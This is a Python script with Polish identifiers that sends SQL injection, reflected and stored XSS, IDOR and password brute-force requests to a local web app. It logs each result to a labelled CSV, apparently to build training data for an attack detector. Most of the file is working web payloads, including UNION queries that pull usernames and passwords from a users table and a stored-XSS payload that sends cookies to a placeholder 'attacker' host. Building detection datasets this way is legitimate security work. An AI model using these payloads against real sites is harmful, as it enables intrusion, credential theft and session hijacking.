import requests
import csv
import time
from datetime import datetime

class AttackRunner:
    def __init__(self, target_url):
        self.target_url = target_url
        self.plik_wynikowy = "wyniki_atakow.csv"
        with open(self.plik_wynikowy, mode="w", newline="", encoding="utf-8") as f:
            writer = csv.writer(f)
            writer.writerow(["Timestamp", "Type", "Payload", "StatusCode", "IsAttack"])
            
        self.session = requests.Session()

    def zapisz_wynik(self, typ, payload, status, is_attack):
        with open(self.plik_wynikowy, mode="a", newline="", encoding="utf-8") as f:
            writer = csv.writer(f)
            writer.writerow([datetime.now().strftime("%H:%M:%S"), typ, payload, status, is_attack])

    def run_sqli_login(self, ilosc=150):
        print("Wysyłanie ataków SQLi (Login)...")
        payloads = [
            "admin' --",
            "admin' OR '1'='1",
            "' OR 1=1 --",
            "admin'/**/OR/**/'1'='1",
            "admin' %0aOR%0a'1'='1",
            "admin' /*!50000OR*/ '1'='1"
            "admin'--",
            "admin' #",
            "admin' OR 1=1--",
            "admin' OR '1'='1'--",
            "' UNION SELECT NULL--",
            "' UNION SELECT NULL,NULL--",
            "admin' AND 1=1--",
            "admin' AND 1=2--",
            "admin' OR SLEEP(5)--",
            "admin') OR ('1'='1",
        ]
        for i in range(ilosc):
            p = payloads[i % len(payloads)]
            res = self.session.post(f"{self.target_url}/login", 
                                data={"username": p, "password": "test"},
                                headers={"X-Simulated-Attack": "SQLi-Login"})
            self.zapisz_wynik("SQLi-Login", p, res.status_code, "TRUE")
            time.sleep(0.1)

    def run_sqli_search(self, ilosc=150):
        print("Wysyłanie ataków SQLi (Search)...")
        payloads = ["' OR 1=1--",
                    "' UNION SELECT 1,2,3,4--",
                    "' UNION SELECT username,password,1,2 FROM users--",
                    "%27%20OR%201=1--",
                    "' AND substr((SELECT password FROM users LIMIT 1),1,1)='a'--",]
        for i in range(ilosc):
            p = payloads[i % len(payloads)]
            res = self.session.get(f"{self.target_url}/search?q={p}", 
                               headers={"X-Simulated-Attack": "SQLi-Search"})
            self.zapisz_wynik("SQLi-Search", p, res.status_code, "TRUE")
            time.sleep(0.1)

    def run_xss_reflected(self, ilosc=150):
        print("Wysyłanie ataków XSS (Reflected)...")
        payloads = [
            "<script>alert(1)</script>", 
            "<svg/onload=alert(1)>",
            "<scr<script>ipt>alert(1)</scr</script>ipt>",
            "<img src=x onerror=alert(1)>",
            "<svg onload=alert(1)>",
            "<script>alert(document.cookie)</script>",
            "<img src=x onerror=alert(document.domain)>",
            "<svg/onload=alert(1)>",
            "<body onload=alert(1)>",
            "<iframe src=javascript:alert(1)>",
            "javascript:alert(1)",
            "<details open ontoggle=alert(1)>",
            "<input autofocus onfocus=alert(1)>",
            "<marquee onstart=alert(1)>"
        ]
        for i in range(ilosc):
            p = payloads[i % len(payloads)]
            res = self.session.get(f"{self.target_url}/search?q={p}", 
                               headers={"X-Simulated-Attack": "XSS-Reflected"})
            self.zapisz_wynik("XSS-Reflected", p, res.status_code, "TRUE")
            time.sleep(0.1)

    def run_xss_stored(self, ilosc=150):
        print("Wysyłanie ataków XSS (Stored)...")
        self.session.post(f"{self.target_url}/login", data={"username": "user1", "password": "pass1"})
        
        payloads = ["<script>alert('StoredXSS')</script>", 
                    "<img src=x onerror=alert(2)>" , 
                    "<script>fetch('http://attacker/?c='+document.cookie)</script>",
                    "<img src=x onerror=alert(1)>",
                    "<svg onload=alert(1)>",
                    "<iframe src=javascript:alert(1)>"]
        for i in range(ilosc):
            p = payloads[i % len(payloads)]
            res = self.session.post(f"{self.target_url}/notes/new", 
                                data={"title": "TestXSS", "content": p},
                                headers={"X-Simulated-Attack": "XSS-Stored"})
            self.zapisz_wynik("XSS-Stored", p, res.status_code, "TRUE")
            time.sleep(0.1)

    def run_idor(self, ilosc=150):
        print("Wysyłanie ataków IDOR...")
        self.session.post(f"{self.target_url}/login", data={"username": "user1", "password": "pass1"})
        
        for i in range(ilosc):
            note_id = (i % 3) + 1 
            res = self.session.get(f"{self.target_url}/note/{note_id}", 
                               headers={"X-Simulated-Attack": "IDOR"})
            self.zapisz_wynik("IDOR", f"note/{note_id}", res.status_code, "TRUE")
            time.sleep(0.1)

    def run_bruteforce(self, ilosc=150):
        print("Wysyłanie ataków Brute-force...")
        passwords = ["123456", "admin", "password", "admin123", "qwerty"]
        for i in range(ilosc):
            p = passwords[i % len(passwords)]
            res = self.session.post(f"{self.target_url}/login", 
                                data={"username": "admin", "password": p},
                                headers={"X-Simulated-Attack": "Bruteforce"})
            self.zapisz_wynik("Bruteforce", p, res.status_code, "TRUE")
            time.sleep(0.1)

    def run_legal_traffic(self, ilosc=150):
        print("Wysyłanie ruchu legalnego...")
        for i in range(ilosc):
            res = self.session.post(f"{self.target_url}/login", 
                                data={"username": "user1", "password": "pass1"},
                                headers={"X-Simulated-Attack": "SAFE"})
            self.zapisz_wynik("SAFE", "user1:pass1", res.status_code, "FALSE")
            time.sleep(0.1)

if __name__ == "__main__":
    bot = AttackRunner("http://localhost:8082")
    bot.run_sqli_login()
    bot.run_sqli_search()
    bot.run_xss_reflected()
    bot.run_xss_stored()
    bot.run_idor()
    bot.run_bruteforce()
    bot.run_legal_traffic()
    print("Zakończono!")